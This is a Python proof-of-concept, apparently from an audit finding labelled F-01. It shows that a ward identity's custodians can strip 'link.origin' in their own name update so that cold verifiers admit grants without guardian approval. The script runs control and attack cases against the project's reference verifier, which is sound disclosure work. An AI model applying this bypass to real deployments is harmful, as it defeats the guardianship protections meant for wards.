#!/usr/bin/env python3
"""PoC F-01: ward non-autonomy bypass by stripping `link.origin` after a registrar-funded FIRSTUPDATE.

Cross-layer interaction (all three rules are individually "decided"):

  * SPEC-02 §3.3 item 3 (SL-LDGR-007): a registrar-funded OP_NAME_FIRSTUPDATE is NOT owner-authored, so
    nothing it writes (explicitly "including link.origin!") takes effect.
  * SPEC-04 §2.2 item 3 (SL-ORIG-003): every 0x0c-bound registration MUST commit link.origin on
    updates[0] "so cold observers inspecting name_history immediately discover ward status from block 0
    of the registration without any blind window", and "removing or altering link.origin in a later
    update NEVER unbinds an already confirmed registration and MUST NOT allow a ward to bypass
    guardianship".
  * SPEC-04 §2.1 item 1: `registered_bindings` is "a local verifier index mapping registration outpoints
    to confirmed 0x0c origin_ids observed on chain" -- but a 0x0c frame commits only
    SHA256(name-binding/1): the registration outpoint is NOT observable on chain, so the index can only
    be filled from an off-chain origin_bundle the verifier has already been shown.
    tools/nc_rpc_adapter.py (the reference cold-observer adapter) never populates it at all.

Result: when the ward's FIRSTUPDATE was registrar-funded (the default shape produced by
`make_name_history` and used by every ward fixture in the suite), the name custodians can publish ONE
owner-authored OP_NAME_UPDATE that drops `link.origin`. For every verifier that has not previously been
handed the origin bundle, the registration is then indistinguishable from the "registrar spoofed
link.origin" case that vector `d16-h13-registrar-firstupdate-spoofed-origin-ignored-admit` REQUIRES to
ADMIT. Grants signed solely by the ward name's own `link.grant` key -- no `guardian_context`, no
`guardian_approvals[]`, no quorum, no slot liveness, no majority cut-off -- are admitted.

The script proves, on ONE chain snapshot:
  1. the registration is a genuine, fully verifying ward binding (verify_origin_and_status -> "ward");
  2. CONTROL: a verifier that happens to hold the off-chain index entry refuses the autonomous grant;
  3. CONTROL: if custodians had preserved link.origin in their own update, the grant is refused;
  4. ATTACK: a cold verifier (no index, no bundle presented) ADMITS the same autonomous grant.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = rm.GENESIS_MAIN


def build() -> dict:
    fx = rm._base_invocation_fixture()   # id/alice issues a mail/read grant (baseline ADMIT)
    of = rm._base_origin_fixture()       # verified ward origin (person, 2 guardian slots)
    keys = of["_keys"]

    alice_pol = fx["_alice_owner_pol"]   # custody script of the ward's name (here: one custodian key)
    alice_reg = fx["_alice_reg"]
    alice_gr = fx["_keys"]["alice_gr"]

    # Re-issue the origin certificate so that the certified ward IS id/alice @ alice_reg.
    op = copy.deepcopy(of["origin_bundle"]["origin"]["payload"])
    op["claims"]["intended_name"] = "id/alice"
    op["claims"]["intended_owner_policy"] = alice_pol
    origin_env = sl.sign_envelope(op, [keys["reg_cred"]["sk"]])
    oid = sl.object_id(op)
    binding = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/alice", "network": "main",
        "origin_id": oid, "owner_policy": alice_pol, "registration": alice_reg, "seq": 1,
        "type": "seallink-name-binding/1",
    }
    ob = copy.deepcopy(of["origin_bundle"])
    ob["origin"] = origin_env
    ob["name_binding"] = binding
    # guardian records are bound to the old origin_id; drop them (slots simply stay initial_vacant).
    ob["guardian_records"] = []
    ob["guardian_assents"] = []
    ob.pop("initial_guardian_disclosures", None)

    chain = fx["chain"]
    och = of["chain"]
    chain["credible_utc_interval"] = och["credible_utc_interval"]
    chain["names"]["id/civil-registry"] = och["names"]["id/civil-registry"]
    chain["names"]["id/parent-a"] = och["names"]["id/parent-a"]
    for txid, tx in och["txs"].items():
        chain["txs"][txid] = copy.deepcopy(tx)
    # the vacant slot 1 was spent by a 0x12 for the OLD origin id -> restore it to plain vacant
    chain["txs"][rm._h32("os1-vac")]["outputs"]["0"].pop("spent_by_txid", None)
    chain["txs"].pop(rm._h32("og1-init-0x12"), None)
    # re-anchor origin (0x09) and binding (0x0c) for the re-issued certificate
    chain["txs"][ob["origin_anchor_txid"]]["opreturn_hex"] = sl.encode_opreturn(0x09, sl.content_addr(origin_env)).hex()
    chain["txs"][ob["name_binding_txid"]]["opreturn_hex"] = sl.encode_opreturn(0x0C, sl.object_id(binding)).hex()

    man_pin = {"h": sl.content_addr(fx["_alice_man"]), "s": 1}
    val_ward = {"link": {"grant": alice_gr["xonly"], "origin": oid}, "m": man_pin}
    val_stripped = {"link": {"grant": alice_gr["xonly"]}, "m": man_pin}

    def history(second_value: dict) -> dict:
        # updates[0]: registrar-funded FIRSTUPDATE (firstupdate_self_funded omitted == False) committing link.origin
        # updates[1]: owner-authored SIGHASH_ALL OP_NAME_UPDATE by the name custodians
        return sv.make_name_history(
            "id/alice", alice_reg, alice_pol, val_ward, first_height=749005, first_only=True,
            extra_updates=[{"txid": rm._h32("alice-custodian-upd"), "confirmed_height": 749015, "value": second_value}],
        )

    return {
        "fx": fx, "ob": ob, "oid": oid, "pins": of["trusted_origin_issuer_pins"],
        "hist_stripped": history(val_stripped), "hist_preserved": history(val_ward),
        "reg_key": f"{alice_reg['txid']}:{alice_reg['vout']}",
    }


def verifier(pins: list) -> sv.Tier1Verifier:
    return sv.Tier1Verifier(
        pinned_network="main", pinned_genesis=GENESIS, operator_min_depth=1,
        trusted_origin_issuer_pins=pins, enforce_schemas=True, require_jsonschema=True,
    )


def run_invocation(ctx: dict, chain_raw: dict) -> sv.VerifierResult:
    fx = ctx["fx"]
    return verifier(ctx["pins"]).verify_invocation(
        fx["invocation"], fx["bundle"], sv.ChainView(chain_raw), sv.FencedJournal.from_dict(fx["journal"]),
        fx["executor_cfg"], actual_message_meta=fx["actual_message_meta"],
    )


def main() -> int:
    ctx = build()
    fx = ctx["fx"]
    grant_p = fx["bundle"]["grants"][0]["payload"]
    print("grant issuer            :", grant_p["issuer"]["name"])
    print("grant has guardian_context / guardian_approvals:",
          "guardian_context" in grant_p, "/", "guardian_approvals" in fx["bundle"]["grants"][0])

    attack_chain = copy.deepcopy(fx["chain"])
    attack_chain["names"]["id/alice"] = ctx["hist_stripped"]
    u0 = attack_chain["names"]["id/alice"]["updates"][0]
    print("updates[0] op/self_funded:", u0["op"], "/", u0.get("firstupdate_self_funded", False))

    # 1. The registration is a genuine ward binding on this very chain snapshot.
    wst, err = verifier(ctx["pins"]).verify_origin_and_status(ctx["ob"], sv.ChainView(attack_chain))
    print("[1] verify_origin_and_status(bundle) ->", (wst or {}).get("capacity"), err)
    genuine_ward = err is None and wst is not None and wst["capacity"] == "ward" \
        and wst["binding"]["registration"] == fx["_alice_reg"]

    # 2. CONTROL: verifier that already holds the off-chain 0x0c index entry.
    idx_chain = copy.deepcopy(attack_chain)
    idx_chain["registered_bindings"] = {ctx["reg_key"]: ctx["oid"]}
    r2 = run_invocation(ctx, idx_chain)
    print("[2] CONTROL  indexed verifier, link.origin stripped  ->", r2.verdict, r2.refusal_code)

    # 3. CONTROL: custodians preserved link.origin in their own update (no index needed).
    keep_chain = copy.deepcopy(fx["chain"])
    keep_chain["names"]["id/alice"] = ctx["hist_preserved"]
    r3 = run_invocation(ctx, keep_chain)
    print("[3] CONTROL  cold verifier, link.origin preserved    ->", r3.verdict, r3.refusal_code)

    # 4. ATTACK: cold verifier, link.origin stripped by the custodians' first own update.
    r4 = run_invocation(ctx, attack_chain)
    print("[4] ATTACK   cold verifier, link.origin stripped     ->", r4.verdict, r4.refusal_code)

    adapter_src = (ROOT / "tools" / "nc_rpc_adapter.py").read_text(encoding="utf-8")
    print("tools/nc_rpc_adapter.py mentions 'registered_bindings':", "registered_bindings" in adapter_src)

    ok = (
        genuine_ward
        and r2.verdict == "REFUSE"
        and r3.verdict == "REFUSE"
        and r4.verdict == "ADMIT"
        and "registered_bindings" not in adapter_src
    )
    print()
    if ok:
        print("A verified ward's autonomous grant (no guardian quorum) is ADMITTED by a cold verifier, while a")
        print("verifier holding off-chain knowledge of the same 0x0c binding refuses it: SL-ORIG-003 item 3 and")
        print("SL-ORIG-006 are violated, and two honest Tier-1 verifiers on the same chain diverge.")
        print("RESULT: CONFIRMED")
        return 0
    print("RESULT: NOT REPRODUCED")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
